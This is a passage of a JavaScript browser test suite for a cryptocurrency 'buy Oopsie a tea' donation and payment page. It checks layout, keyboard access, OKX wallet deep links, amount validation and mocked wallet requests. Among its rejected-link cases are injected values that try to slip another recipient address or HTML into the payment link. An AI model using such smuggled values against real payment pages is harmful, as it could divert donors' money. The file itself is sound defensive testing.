    for (const path of ["/donate/", "/ckb/donate/", "/ar/donate/", "/ku/donate/", "/pt-br/donate/", "/tr/donate/"]) {
      for (const [width, height] of [[320, 568], [360, 640], [390, 664], [390, 844], [1366, 800]]) {
        await size(width, height);
        await run("localStorage.clear()");
        await ready(path);
        await click("#gift button");
        for (const step of ["#amount", "#ask", "#send"]) {
          await until(`${$(step)}.checkVisibility() && !${$("#send")}.classList.contains("busy")`);
          const seen = await run(`(() => {
            const window = ${$("#pay")}.getBoundingClientRect(), all = [...document.querySelectorAll("#pay button, #pay .field input, #pay summary, #pay a")].filter((el) => el.checkVisibility());
            const roll = ${$("#roll")}, box = (el) => el.getBoundingClientRect(), hands = [...document.querySelectorAll(".holder i")].map(box);
            const main = [...document.querySelectorAll(${step === "#send" ? '"#send .qr, #send .buy, #sum, #much, #copy"' : '"#pay h2, #pay form button"'})].filter((el) => el.checkVisibility()).map(box);
            const line = ${$("#send .line")}.checkVisibility() ? box(${$("#send .line")}).top : innerHeight;
            return { inside: window.left >= 0 && window.right <= innerWidth && window.top >= 0 && window.bottom <= innerHeight, scrolls: (${step !== "#send"} || innerHeight > 700) && roll.scrollHeight > roll.clientHeight,
              hidden: main.filter((one) => one.top < box(roll).top || one.bottom > Math.min(box(roll).bottom, line)).length, held: hands.length === 6 && !hands.some((hand) => main.some((one) => one.top < hand.bottom && one.left < hand.right && one.right > hand.left)),
              sideways: roll.scrollWidth > roll.clientWidth, wide: document.documentElement.scrollWidth > innerWidth, small: all.filter((el) => el.offsetHeight < 44 || el.offsetWidth < 44).map((el) => el.outerHTML) };
          })()`);
          assert.deepEqual(seen, { inside: true, scrolls: false, hidden: 0, held: true, sideways: false, wide: false, small: [] }, `${path} ${width} ${step}`);
          if (step === "#send") {
            // The whole address opens with the keyboard, is the only one, and stays there for another network.
            await run(`${$("#all")}.focus()`);
            await press("Enter");
            await run(`${$('[name="usdt"][value="bnb"]')}.click()`);
            await until(`!${$("#send")}.classList.contains("busy")`);
            assert.deepEqual(await run(`(() => {
              const seen = [...document.querySelectorAll("#whole code")].filter((el) => el.checkVisibility());
              const way = (el) => getComputedStyle(el).direction;
              return [seen.length, seen[0].dataset.address, way(seen[0]), way(${$(".sum")}), ${$("#all")}.ariaExpanded, ${$("#roll")}.scrollWidth > ${$("#roll")}.clientWidth];
            })()`), [1, "ethereum", "ltr", "ltr", "true", false], `${path} ${width}`);
            // The button for OKX, or the two tabs, are large enough, and the rest is still in sight.
            await press("Enter");
            const okx = await run(`(() => {
              const roll = ${$("#roll")}, box = (el) => el.getBoundingClientRect(), all = [...document.querySelectorAll("#tabs button, #okx")].filter((el) => el.checkVisibility());
              const line = innerHeight > 620 ? box(${$("#send .line")}).top : innerHeight;
              return { all: all.length, small: all.filter((el) => el.offsetHeight < 44 || el.scrollWidth > el.clientWidth).length, sideways: roll.scrollWidth > roll.clientWidth,
                scrolls: innerHeight > 700 && roll.scrollHeight > roll.clientHeight, hidden: innerHeight > 620 && box(${$("#copy")}).bottom > line };
            })()`);
            assert.deepEqual(okx, { all: okx.all, small: 0, sideways: false, scrolls: false, hidden: false }, `${path} ${width}`);
            assert.ok(okx.all === 1 || okx.all === 2);
            // The list of the networks: all boxes are the same, and nothing touches the edge of the window.
            await run(`${$('[data-coin="usdt"] summary')}.click()`);
            const list = await run(`(() => {
              const roll = ${$("#roll")}, sheet = ${$(".sheet")}.getBoundingClientRect(), boxes = [...document.querySelectorAll('[data-coin="usdt"] label')];
              roll.scrollTop = roll.scrollHeight;
              const all = boxes.map((el) => el.getBoundingClientRect());
              const names = [...document.querySelectorAll('[data-coin="usdt"] label small span')].filter((el) => el.getClientRects().length !== 1);
              return { high: new Set(all.map((box) => Math.round(box.height))).size, broken: names.length, gap: Math.round(sheet.bottom - Math.max(...all.map((box) => box.bottom)) - (Math.min(...all.map((box) => box.left)) - sheet.left)) };
            })()`);
            assert.deepEqual([list.high, list.broken, list.gap >= 0 && list.gap <= 2], [1, 0, true], `${path} ${width} ${JSON.stringify(list)}`);
            // Only the buttons have a frame for the keyboard, and not the whole window.
            assert.deepEqual(await run(`[${$("#pay")}, ${$("#back")}].map((el) => { el.focus(); return [document.activeElement === el, getComputedStyle(el).outlineStyle]; })`), [[true, "none"], [true, "solid"]]);
          }
          if (step === "#ask") await type("Sara");
          if (step !== "#send") await press("Enter");
        }
      }
    }
  });
});

test("the two ways to pay with OKX fit on every screen, and the steps follow the network", { skip }, async () => {
  const change = (name, data) => name !== "/tea.js" ? data : data.replace("const BOT", `
    const real = fetch;
    globalThis.fetch = async (url, options) => {
      if (!url.startsWith("https://oopsdex-mcp.ultradevx.dev/tea")) return real(url, options);
      if (url.endsWith("/look")) return new Response(null, { status: 202 });
      return Response.json({ amount: { usdt: "0.248859", usdc: "0.248871" }[JSON.parse(options.body).coin], ticket: "x" });
    };\nconst BOT`);
  await drive("/donate/", change, async ({ run, until, size, go, still, press, click, touch }) => {
    await still();
    const unsafeCharMap = {
      "<": "\\u003C",
      ">": "\\u003E",
      "/": "\\u002F",
      "\\u2028": "\\u2028",
      "\\u2029": "\\u2029"
    };
    const escapeUnsafeChars = (str) => str.replace(/[<>/\u2028\u2029]/g, (ch) => unsafeCharMap[ch]);
    const $ = (selector) => `document.querySelector(${escapeUnsafeChars(JSON.stringify(selector))})`;
    const settled = () => until(`!${$("#send")}.classList.contains("busy") && ${$("#other")}.hidden === false`);
    const look = () => run(`(() => {
      const box = (el) => el.getBoundingClientRect(), roll = ${$("#roll")}, sheet = box(${$("#pay")}), seen = (el) => el.checkVisibility();
      const all = [...document.querySelectorAll("#pay button, #pay a, #pay summary")].filter(seen), line = ${$("#send .line")};
      const end = seen(line) && getComputedStyle(line).position === "sticky" ? box(line).top : box(roll).bottom;
      return { small: all.filter((el) => el.offsetHeight < 44 || el.offsetWidth < 44 || el.scrollWidth > el.clientWidth + 1).map((el) => el.id || el.textContent), sideways: roll.scrollWidth > roll.clientWidth || document.documentElement.scrollWidth > innerWidth,
        inside: sheet.left >= 0 && sheet.right <= innerWidth && sheet.top >= 0 && sheet.bottom <= innerHeight,
        hidden: innerHeight < 700 ? 0 : [...document.querySelectorAll("#send .qr, #copy, #sum, #much, #tabs, #kinds, .kind")].filter((el) => seen(el) && (box(el).bottom > end || box(el).top < box(roll).top)).map((el) => el.id || el.className).length };
    })()`);
    const fits = { small: [], sideways: false, inside: true, hidden: 0 };
    const guided = () => run(`(() => {
      const seen = (what) => [...document.querySelectorAll("#guide " + what)].filter((el) => el.checkVisibility()).map((el) => el.textContent.replace(/[\u2060\u2066-\u2069]/g, ""));
      return [seen("li > p b"), [...document.querySelectorAll("#guide [data-address]:not([hidden])")].map((el) => el.textContent), seen("#sum"), getComputedStyle(${$("#guide b")}).direction];
    })()`);
    for (const [width, height, phone] of [[320, 568, true], [360, 640, true], [390, 664, true], [390, 844, true], [320, 568], [1366, 800]]) {
      await size(width, height);
      await touch(Boolean(phone));
      for (const path of ["/donate/", "/ckb/donate/", "/ar/donate/", "/ku/donate/", "/pt-br/donate/", "/tr/donate/"]) {
        const where = `${path} ${width}x${height}${phone ? " phone" : ""}`;
        await go("/404.html");
        await until('location.pathname === "/404.html"');
        await run("localStorage.clear()");
        await go(path);
        await until(`location.pathname === "${path}" && document.readyState === "complete" && document.fonts.status === "loaded"`);
        assert.equal(await run('matchMedia("(pointer: coarse)").matches'), Boolean(phone), where);
        await run(`${$("#gift > button")}.click(), ${$("#amount")}.requestSubmit(), ${$("#nick")}.value = "Sara", ${$("#ask")}.requestSubmit()`);
        await settled();
        assert.deepEqual(await look(), fits, where);
        if (phone && height > 620) { // on Solana, there are the most buttons
          await run(`${$('[name="usdt"][value="solana"]')}.click()`);
          await settled();
          assert.deepEqual([await look(), await run(`["pays", "wallet", "simple"].every((id) => document.getElementById(id).checkVisibility()) && ${$("#copy")}.getBoundingClientRect().bottom <= ${$("#roll")}.getBoundingClientRect().bottom`)], [fits, true], `${where} solana`);
          await run(`${$('[name="usdt"][value="polygon"]')}.click()`);
          await settled();
        }
        if (phone) {
          // Only with the keyboard: into the two ways, and to the steps
          await run(`${$("#pays")}.focus()`);
          await press("Enter");
          assert.deepEqual(await look(), fits, `${where} the two ways`);
          assert.deepEqual(await run(`[${$("#okx")}.href, document.activeElement.id]`), [okxLink(`https://oopsdex.com${path.replace("donate/", "pay/")}#polygon-usdt-0.248859`), "picks"], where);
          await press("Tab");
          assert.equal(await run("document.activeElement.id"), "okx");
          await press("Tab");
          assert.equal(await run("document.activeElement.id"), "withdraw");
          await press("Enter");
          assert.equal(await run("document.activeElement.id"), "byhand");
        } else {
          await run(`${$('[name="usdt"][value="polygon"]')}.click()`);
          await settled();
          await click("#app");
          assert.deepEqual([await look(), await run(`["web3", "exchange"].map((id) => document.getElementById(id).ariaPressed)`)], [fits, ["true", "false"]], `${where} the wallet`);
          await run(`${$("#exchange")}.focus()`);
          await press("Enter");
          assert.deepEqual(await run(`[document.activeElement.id, ...["web3", "exchange"].map((id) => document.getElementById(id).ariaPressed)]`), ["exchange", "false", "true"], where);
        }
        assert.deepEqual(await look(), fits, `${where} the steps`);
        // Every other network, chosen while the steps are open
        const want = (short, on, sum) => [[`Assets > Withdraw > ${short} > On-chain`, NETWORKS[on][0]], [NETWORKS[on][1]], [sum], "ltr"];
        assert.deepEqual(await guided(), want("USDT", "polygon", "0.248859"), where);
        for (const on of ["solana", "tron", "bnb", "ethereum", "arbitrum"]) {
          await run(`${$('[data-coin="usdt"] summary')}.click(), ${$(`[name="usdt"][value="${on}"]`)}.click(), ${$('[data-coin="usdt"] details')}.open = false`);
          await settled();
          assert.deepEqual(await guided(), want("USDT", on, "0.248859"), `${where} ${on}`);
          assert.deepEqual(await look(), fits, `${where} ${on}`);
        }
        // And another coin
        await run(`${$("#pay")}.close(), ${$('[name="coin"][value="usdc"]')}.click(), ${$("#gift > button")}.click()`);
        await until(`${$("#sum")}.textContent === "0.248871"`);
        const first = phone ? "polygon" : "solana";
        assert.deepEqual(await guided(), want("USDC", first, "0.248871"), where);
        assert.equal(await run(`${$("#pay")}.getAttribute("aria-labelledby")`), phone ? "byhand" : "sum", where);
        // Who sent another amount doesn't see the steps anymore.
        await run(`${$("#other")}.click(), ${$("#real")}.value = "3", ${$("#differs")}.requestSubmit()`);
        assert.deepEqual([await run(`${$("#guide")}.checkVisibility() || ${$("#mind")}.checkVisibility() || ${$("#copy")}.checkVisibility()`), await run("document.activeElement.id"), await run(`${$("#pay")}.getAttribute("aria-labelledby")`)], [false, "sum", "sum"], where);
      }
    }
    await touch(false);
  });
});

test("Oopsie holds the table, and nothing on donate/ covers something else", { skip }, async () => {
  await drive("/donate/", (name, data) => data, async ({ run, until, size, go, still, press }) => {
    await still();
    for (const [width, height] of [[320, 568], [390, 844], [1440, 900]]) {
      for (const path of ["/donate/", "/ckb/donate/"]) {
        await size(width, height);
        await go(path);
        await until(`location.pathname === "${path}" && document.readyState === "complete" && document.fonts.status === "loaded"`);
        await run(`document.querySelector('[name="coin"]').focus()`);
        await press("Tab", 8); // back and in again with the keyboard, for its outline
        await press("Tab");
        assert.deepEqual(await run(`(() => {
          const box = (el) => el.getBoundingClientRect(), coin = document.querySelector('[name="coin"]:checked').parentElement;
          const meet = (a, b) => a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
          const hands = [...document.querySelectorAll(".scene .hands i")].map(box), frame = box(document.querySelector(".scene .oopsie")), tea = box(document.querySelector(".scene .tea"));
          const { outlineStyle, outlineWidth, outlineOffset } = getComputedStyle(coin), gap = parseFloat(outlineOffset), more = gap + parseFloat(outlineWidth), { left, right, top, bottom } = box(coin);
          const inside = [...coin.querySelectorAll("img, span")].map(box);
          return {
            hands: hands.length, seen: hands.every((hand) => hand.left >= 0 && hand.right <= innerWidth), tea: hands.some((hand) => meet(hand, tea)),
            sides: hands.filter((hand) => hand.left < frame.left).length, outline: outlineStyle,
            around: inside.every((one) => one.left >= left - gap && one.right <= right + gap && one.top - 6 >= top - gap && one.bottom <= bottom + gap),
            free: !hands.some((hand) => meet(hand, { left: left - more, right: right + more, top: top - more, bottom: bottom + more })) && bottom + more <= box(document.querySelector("#gift button")).top,
            moves: document.getAnimations().length,
          };
        })()`), { hands: 6, seen: true, tea: false, sides: 3, outline: "solid", around: true, free: true, moves: 0 }, `${path} ${width}`);
      }
    }
  });
});

test("donate/ works in a browser that keeps nothing, and only reaches our bot", { skip }, async () => {
  const seen = await visit("/donate/", (name, data) => {
    if (name === "/tea.js") {
      return data.replace("const BOT", `Object.defineProperty(globalThis, "localStorage", { get() { throw new Error("not allowed"); } });
        const blocked = [];
        document.addEventListener("securitypolicyviolation", ({ blockedURI }) => blocked.push(blockedURI));
        globalThis.blocked = blocked;\nconst BOT`);
    }
    return name !== "/donate.js" ? data : `${data}
      const wait = () => new Promise((done) => setTimeout(done, 50));
      form.querySelector("button").click();
      amount.requestSubmit();
      nick.value = "Sara";
      ask.requestSubmit(); // the real address, but this Chrome can't reach it
      while (again.hidden) await wait();
      await fetch("https://oopsdex-mcp.ultradevx.dev/tea/look").catch(() => {});
      const names = [...blocked];
      await fetch("https://oopsdex-mcp.ultradevx.dev/other").catch(() => {});
      await fetch("https://example.com/").catch(() => {});
      await wait();
      await fetch("/told", { method: "POST", body: JSON.stringify({ title: sum.ariaLabel, names, others: blocked.length }) });`;
  });
  assert.deepEqual(seen, { title: "Send 1 USDT", names: [], others: 2 }, "the rule of the page allows only the addresses for the names");
});

// The page pay/: a mistake here costs people money, so the test knows each payment by heart. Another program made
// these texts too (the package ethers), and pay_test.go has the same contracts.
const OURS = "0xa99daea41a930b3bc5ca6846b8c79a12cfb799a5", THEIRS = "0x1111111111111111111111111111111111111111", ID = `0x${"ab".repeat(32)}`;
const SIX = "0xa9059cbb000000000000000000000000a99daea41a930b3bc5ca6846b8c79a12cfb799a5000000000000000000000000000000000000000000000000000000000003cc1b"; // 0.248859
const EIGHTEEN = "0xa9059cbb000000000000000000000000a99daea41a930b3bc5ca6846b8c79a12cfb799a500000000000000000000000000000000000000000000000003741ff12628b000"; // the same on BNB Chain
const PAYMENTS = { // [chain, to, value, data, what people read]
  "ethereum-eth-0.000331172": ["0x1", OURS, "0x12d32fd6b6800", "0x", "ETH on Ethereum"],
  "base-eth-0.000331172": ["0x2105", OURS, "0x12d32fd6b6800", "0x", "ETH on Base"],
  "arbitrum-eth-0.000331172": ["0xa4b1", OURS, "0x12d32fd6b6800", "0x", "ETH on Arbitrum"],
  "ethereum-usdt-0.248859": ["0x1", "0xdac17f958d2ee523a2206206994597c13d831ec7", "0x0", SIX, "USDT on Ethereum"],
  "ethereum-usdc-0.248859": ["0x1", "0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48", "0x0", SIX, "USDC on Ethereum"],
  "base-usdc-0.248859": ["0x2105", "0x833589fcd6edb6e08f4c7c32d4f71b54bda02913", "0x0", SIX, "USDC on Base"],
  "arbitrum-usdt-0.248859": ["0xa4b1", "0xfd086bc7cd5c481dcc9c85ebe478a1c0b69fcbb9", "0x0", SIX, "USDT on Arbitrum"],
  "arbitrum-usdc-0.248859": ["0xa4b1", "0xaf88d065e77c8cc2239327c5edb3a432268e5831", "0x0", SIX, "USDC on Arbitrum"],
  "polygon-usdt-0.248859": ["0x89", "0xc2132d05d31c914a87c6611c10748aeb04b58e8f", "0x0", SIX, "USDT on Polygon"],
  "polygon-usdc-0.248859": ["0x89", "0x3c499c542cef5e3811e1192ce70d8cc03d5c3359", "0x0", SIX, "USDC on Polygon"],
  "bnb-usdt-0.248859": ["0x38", "0x55d398326f99059ff775485246999027b3197955", "0x0", EIGHTEEN, "USDT on BNB Chain"],
  "bnb-usdc-0.248859": ["0x38", "0x8ac76a51cc950d9822d68b83fe1ad97b32cd580d", "0x0", EIGHTEEN, "USDC on BNB Chain"],
};
const sending = ([, to, value, data]) => ({ method: "eth_sendTransaction", params: [{ from: THEIRS, to, value, data }] });
const switching = ([chainId]) => ({ method: "wallet_switchEthereumChain", params: [{ chainId }] });
const [WHO, WHERE] = [{ method: "eth_requestAccounts", params: [] }, { method: "eth_chainId", params: [] }];

// pretend is a wallet that writes down every question. does can give another answer, or an error.
function pretend(chain, does = {}) {
  const calls = [];
  return { calls, async request(question) {
    calls.push(structuredClone(question));
    const { method, params } = question;
    if (method in does) return does[method](params);
    if (method === "eth_requestAccounts") return ["0x1111111111111111111111111111111111111111"];
    if (method === "eth_chainId") return chain;
    if (method === "wallet_switchEthereumChain") return chain = params[0].chainId, null;
    if (method === "eth_sendTransaction") return `0x${"ab".repeat(32)}`;
    throw new Error(`nobody may call ${method}`);
  } };
}

test("the link to OKX has the page in it", () => {
  assert.equal(okxLink("https://oopsdex.com/pay/#polygon-usdt-0.248859"),
    "https://web3.okx.com/download?deeplink=okx%3A%2F%2Fwallet%2Fdapp%2Furl%3FdappUrl%3Dhttps%253A%252F%252Foopsdex.com%252Fpay%252F%2523polygon-usdt-0.248859");
  // What the website of OKX and the app read from it, one after the other
  for (const page of ["https://oopsdex.com/pt-br/pay/#arbitrum-eth-0.000331172", "https://example.com/?a=1&b=%20+#c"]) {
    const app = new URL(okxLink(page)).searchParams.get("deeplink");
    assert.ok(app.startsWith("okx://wallet/dapp/url?dappUrl="), app);
    assert.equal(new URL(app).searchParams.get("dappUrl"), page);
  }
  assert.ok(qr(okxLink("https://oopsdex.com/pt-br/pay/#arbitrum-usdt-1000.248859")).size <= 53, "it must fit into our QR code");
});

test("only a clean amount becomes a payment", () => {
  for (const [coin, amount, decimals, want] of [["usdt", "0.08", 6, 80_000n], ["usdt", "0.248859", 6, 248_859n], ["usdt", "0.248859", 18, 248_859_000_000_000_000n], ["usdc", "1000", 6, 1_000_000_000n],
    ["usdc", "12.50", 6, 12_500_000n], ["eth", "0.000331172", 18, 331_172_000_000_000n], ["eth", "0.123456789012345678", 18, 123_456_789_012_345_678n], ["eth", "1", 18, 10n ** 18n]]) {
    assert.equal(allowed(coin, amount, decimals), want, `${amount} ${coin}`);
  }
  for (const wrong of ["", "0", "0.079999", "1000.000001", "1001", "99999", "0.2488591", "1.", ".5", "00.5", "01", "1.2.3", "-1", "+1", "1e2", "0x10", "1,5", " 1", "1 ", "1\n", "\u0661", "NaN", "Infinity"]) {
    assert.equal(allowed("usdt", wrong, 6), null, JSON.stringify(wrong));
  }
  for (const wrong of ["0.000009", "1.000000000000000001", "0.1234567890123456789"]) assert.equal(allowed("eth", wrong, 18), null, wrong);
});

test("a wallet gets one payment, and no other question", async () => {
  const pay = { chain: "137", to: OURS, token: PAYMENTS["polygon-usdt-0.248859"][1], units: 248_859n };
  const right = sending(PAYMENTS["polygon-usdt-0.248859"]), change = switching(["0x89"]);
  const fails = (error) => () => { throw error; };
  const stays = { wallet_switchEthereumChain: () => null };
  for (const [what, chain, does, answer, calls, asked] of [
    ["the right network", "0x89", {}, "sent", [WHO, WHERE, right], 1],
    ["a wallet with another way to write it", 137, {}, "sent", [WHO, WHERE, right], 1],
    ["another network", "0x1", {}, "sent", [WHO, WHERE, change, WHERE, right], 1],
    ["a wallet that only says that it changed", "0x1", stays, "network", [WHO, WHERE, change, WHERE], 0],
    ["a network that the wallet doesn't know", "0x1", { wallet_switchEthereumChain: fails({ code: 4902 }) }, "network", [WHO, WHERE, change], 0],
    ["no to the network", "0x1", { wallet_switchEthereumChain: fails({ code: 4001 }) }, "no", [WHO, WHERE, change], 0],
    ["no to the address", "0x89", { eth_requestAccounts: fails({ code: 4001 }) }, "no", [WHO], 0],
    ["no address", "0x89", { eth_requestAccounts: () => [] }, "failed", [WHO], 0],
    ["a strange address", "0x89", { eth_requestAccounts: () => ["TFXz9hV2fpSLMAeroogTn6ShrgNkNWAVgS"] }, "failed", [WHO], 0],
    ["a strange network", "polygon", {}, "failed", [WHO, WHERE], 0],
    ["another question first", "0x89", { eth_requestAccounts: fails({ code: -32002 }) }, "waits", [WHO], 0],
    ["no to the payment", "0x89", { eth_sendTransaction: fails({ code: 4001 }) }, "no", [WHO, WHERE, right], 1],
    ["no inside of another error", "0x89", { eth_sendTransaction: fails({ code: -32603, data: { originalError: { code: 4001 } } }) }, "no", [WHO, WHERE, right], 1],
    ["no as a text", "0x89", { eth_sendTransaction: fails("User rejected the request") }, "no", [WHO, WHERE, right], 1],
    ["not enough money", "0x89", { eth_sendTransaction: fails({ code: -32000, message: "insufficient funds for gas * price + value" }) }, "money", [WHO, WHERE, right], 1],
    ["an unknown error", "0x89", { eth_sendTransaction: fails({ code: -32603, message: "timeout" }) }, "unsure", [WHO, WHERE, right], 1],
    ["no error at all", "0x89", { eth_sendTransaction: fails(undefined) }, "unsure", [WHO, WHERE, right], 1],
    ["an answer without an ID", "0x89", { eth_sendTransaction: () => null }, "unsure", [WHO, WHERE, right], 1],
  ]) {
    const wallet = pretend(chain, does);
    let times = 0;
    assert.equal(await ask(wallet, pay, () => times++), answer, what);
    assert.deepEqual([wallet.calls, times], [calls, asked], what);
  }
  // With a mistake in our own page, the wallet must not get a payment.
  for (const wrong of [{ to: "" }, { to: "TFXz9hV2fpSLMAeroogTn6ShrgNkNWAVgS" }, { token: "" }, { token: undefined }, { token: "0x1" }]) {
    const wallet = pretend("0x89");
    assert.equal(await ask(wallet, { ...pay, ...wrong }), "failed");
    assert.deepEqual(wallet.calls, [WHO]);
  }
});

test("the page pay/ shows a payment, and asks for exactly that one", { skip }, async () => {
  // The wallet is in the page before our script, like in an app. The rule of the page stays.
  let setup = "";
  const page = (name, data) => (name !== "/pay.js" ? data : `${pretend}
    const stray = globalThis.stray = []; // what the page saves, or can't send
    const save = Storage.prototype.setItem;
    Storage.prototype.setItem = function (...all) { stray.push(all); return save.apply(this, all); };
    document.addEventListener("securitypolicyviolation", ({ blockedURI }) => stray.push(blockedURI));
    ${setup}\n${data}\nglobalThis.ready = true;`);
  await drive("/pay/", page, async ({ run, until, size, go, click, press, still }) => {
    await still();
    await size(390, 844);
    const open = async (link, script, folder = "") => {
      setup = script;
      await go("/404.html");
      await until(`location.pathname === "/404.html" && document.readyState === "complete"`);
      await go(`/${folder}pay/#${link}`);
      await until(`location.pathname === "/${folder}pay/" && globalThis.ready && document.readyState === "complete"`);
    };
    const seen = () => run(`(() => {
      const text = (all) => [...document.querySelectorAll(all)].filter((one) => one.checkVisibility()).map((one) => one.innerText.replace(/[\u2068\u2069]/g, "").replace(/\\s+/g, " ").trim());
      return { title: text("#title")[0], coin: text(".coin"), price: text("#price"), problem: text("#problem"), buttons: text(".wallet button, .wallet .button"), links: text(".wallet p a"), hash: location.hash };
    })()`);
    const calls = () => run("okxwallet.calls");
    const wallet = (chain, does = "{}") => `window.okxwallet = pretend("${chain}", ${does});`;
    const other = `window.ethereum = { request() { stray.push("the wrong wallet"); } };`;

    // Every payment, also from another network
    for (const [link, all] of Object.entries(PAYMENTS)) {
      const [, , , , name] = all, [, coin, amount] = link.split("-"), price = `${amount} ${coin.toUpperCase()}`;
      await open(link, wallet("0xa") + other);
      assert.deepEqual(await seen(), { title: "Buy Oopsie a tea", coin: [name], price: [price], problem: [], buttons: [`Pay ${price}`], links: [], hash: `#${link}` });
      assert.deepEqual(await calls(), [], "it asks the wallet for something before the click");
      await click("#button");
      await until(`!document.getElementById("sent").hidden`);
      assert.deepEqual(await calls(), [WHO, WHERE, switching(all), WHERE, sending(all)], link);
      assert.deepEqual(await seen(), { title: "Sent. Oopsie looks for your tea.", coin: [name], price: [price], problem: [], buttons: [], links: ["open the thank-you list"], hash: `#sent-${link}` });
      assert.deepEqual(await run("stray"), [], "it saves or sends something");
    }

    // After it is sent, the page never asks again: not when it loads again, and not in another language.
    await run("ready = false, location.reload()");
    await until("globalThis.ready");
    assert.deepEqual([(await seen()).buttons, await calls()], [[], []]);
    assert.ok(await run(`[...document.querySelectorAll(".languages a")].every((link) => link.hash === location.hash)`));

    // The whole address
    const tea = "polygon-usdt-0.248859", all = PAYMENTS[tea];
    await open(tea, wallet("0x89"));
    assert.equal(await run(`document.querySelector(".wallet summary").innerText.replace(/\\s+/g, " ").trim()`), "To 0xa99dae…b799a5 Show all");
    assert.equal(await run(`document.getElementById("to").checkVisibility()`), false);
    await click(".wallet summary");
    assert.deepEqual(await run(`(({ textContent }) => [textContent, document.getElementById("to").checkVisibility()])(document.getElementById("to"))`), [OURS, true]);

    // Two clicks, and two more while the wallet waits, are one question. If the page loads again in the
    // meantime, somebody has to look into the wallet first.
    await open(tea, wallet("0x89", "{ eth_sendTransaction: () => new Promise((done) => { globalThis.yes = done; }) }"));
    await run(`(button => { button.click(); button.click(); })(document.getElementById("button"))`);
    await until("globalThis.yes");
    await click("#button");
    assert.deepEqual(await calls(), [WHO, WHERE, sending(all)]);
    assert.deepEqual((await seen()).problem, ["Look in your wallet, and say yes or no there."]);
    await run("ready = false, location.reload()");
    await until("globalThis.ready");
    const look = ["Look in your wallet first. Only try again if the payment isn't there."];
    assert.deepEqual(await seen(), { title: "Buy Oopsie a tea", coin: ["USDT on Polygon"], price: ["0.248859 USDT"], problem: look, buttons: ["Try again"], links: [], hash: `#asked-${tea}` });
    assert.deepEqual(await calls(), []);

    // What can go wrong
    const says = (code, method = "eth_sendTransaction") => `{ ${method}: () => { throw { code: ${code} }; } }`;
    for (const [script, problem, buttons, start = ""] of [
      [wallet("0x89", says(4001)), ["You said no, so nothing was sent."], ["Pay 0.248859 USDT"]],
      [wallet("0x89", says(-32603)), look, ["Try again"]],
      [wallet("0x89", says(4001)), look, ["Try again"], "asked-"], // the first one can still be on its way
      [wallet("0x1", says(4902, "wallet_switchEthereumChain")), ["Your wallet isn't on Polygon. Choose it there, and try again."], ["Pay 0.248859 USDT"]],
      [wallet("0x89", says(-32002, "eth_requestAccounts")), ["Your wallet has another question open. Answer that one first."], ["Pay 0.248859 USDT"]],
      [wallet("0x89", says(-32002)), ["Your wallet has another question open. Answer that one first."], ["Try again"]], // maybe it is this payment
      [wallet("0x89", `{ eth_sendTransaction() { throw { code: -32000, message: "insufficient funds" }; } }`), ["Your wallet doesn't have enough for the tea and the fee."], ["Pay 0.248859 USDT"]],
      [wallet("0x89", "{ eth_requestAccounts: () => null }"), ["That didn't work, and nothing was sent. Try it again."], ["Pay 0.248859 USDT"]],
      ["", ["This browser has no wallet. Open the page in the OKX app."], ["Open in OKX"]],
    ]) {
      await open(start + tea, script);
      await click("#button");
      await until(`document.getElementById("problem").textContent && !/yes or no/.test(document.getElementById("problem").textContent)`);
      const { problem: got, buttons: shown, hash } = await seen();
      assert.deepEqual([got, shown, hash], [problem, buttons, `#${buttons[0] === "Try again" ? "asked-" : ""}${tea}`]);
    }
    assert.equal(await run(`document.getElementById("okx").href`), okxLink(await run("location.href")));

    // It works again after a no, and with a wallet that isn't from OKX.
    await open(tea, `let no = true; window.okxwallet = {}; window.ethereum = pretend("0x89", { eth_sendTransaction() { if (no) { no = false; throw { code: 4001 }; } return "0x" + "ab".repeat(32); } });`);
    await click("#button");
    await until(`/said no/.test(document.getElementById("problem").textContent)`);
    await click("#button");
    await until(`!document.getElementById("sent").hidden`);
    assert.deepEqual(await run("ethereum.calls"), [WHO, WHERE, sending(all), WHO, WHERE, sending(all)]);

    // A wrong link has no button. Nothing in it can change where the money goes.
    const [incomplete, unknown, amount] = ["This link isn't complete, so there is nothing to pay.", "We don't take this coin on this network.", "The amount must be a number from 0.08 USDT to 1000 USDT."];
    for (const [link, problem] of [["", incomplete], ["polygon-usdt", incomplete], ["polygon-usdt--1", incomplete], ["polygon-usdt-1e3", incomplete], [`polygon-usdt-1-${THEIRS}`, incomplete], [`polygon-usdt-1&to=${THEIRS}`, incomplete], ["polygon-usdt-1<b>", incomplete],
      ["polygon-eth-0.1", unknown], ["base-usdt-1", unknown], ["solana-usdt-1", unknown], ["tron-usdt-1", unknown], ["constructor-usdt-1", unknown],
      ["polygon-usdt-0.0799", amount], ["polygon-usdt-1000.01", amount], ["polygon-usdt-0.2488591", amount], ["polygon-usdt-1.2.3", amount], ["sent-polygon-usdt-5000", amount],
      ["base-eth-2", "The amount must be a number from 0.00001 ETH to 1 ETH."]]) {
      await open(link, wallet("0x89"));
      assert.deepEqual(await seen(), { title: "Buy Oopsie a tea", coin: [], price: [], problem: [problem], buttons: [], links: ["Choose a tea"], hash: link && `#${new URL(`http://x/#${link}`).hash.slice(1)}` }, link);
      assert.deepEqual(await calls(), []);
    }

    // Another link in the same tab is another tea. "Skip to the content" isn't one.
    await open(tea, wallet("0x89"));
    await run(`ready = false, location.hash = "#base-eth-0.000331172"`);
    await until(`globalThis.ready && document.getElementById("button").textContent.includes("0.000331172")`);
    await run(`document.querySelector(".skip").click()`);
    await until(`location.hash === "#base-eth-0.000331172"`);
    assert.deepEqual((await seen()).coin, ["ETH on Base"]);

    // Everything is in sight, in every language, and an amount is never cut off.
    for (const [width, height] of [[320, 568], [360, 640], [390, 844], [1440, 900]]) {
      await size(width, height);
      for (const [folder, link] of [["", tea], ["ckb/", tea], ["ar/", "bnb-usdc-1000"], ["ku/", tea], ["tr/", tea], ["pt-br/", "arbitrum-eth-0.123456789012345678"]]) {
        await open(link, wallet("0x89"), folder);
        const { wide, inside, bottom, left } = await run(`(() => {
          const box = (all) => document.querySelector(all).getBoundingClientRect(), [frame, number, unit, button] = ["#price", "#price b", "#price span", "#button"].map(box);
          return { wide: document.documentElement.scrollWidth > innerWidth, inside: [number, unit].every((one) => one.left >= frame.left && one.right <= frame.right && one.bottom <= frame.bottom), bottom: button.bottom, left: number.left < unit.left || number.bottom <= unit.top + 9 };
        })()`);
        assert.deepEqual([wide, inside, left], [false, true, true], `${folder} ${width}`);
        if (height > 600) assert.ok(bottom <= height, `${folder} ${width}: the button is ${Math.round(bottom - height)} pixels too low`);
      }
    }

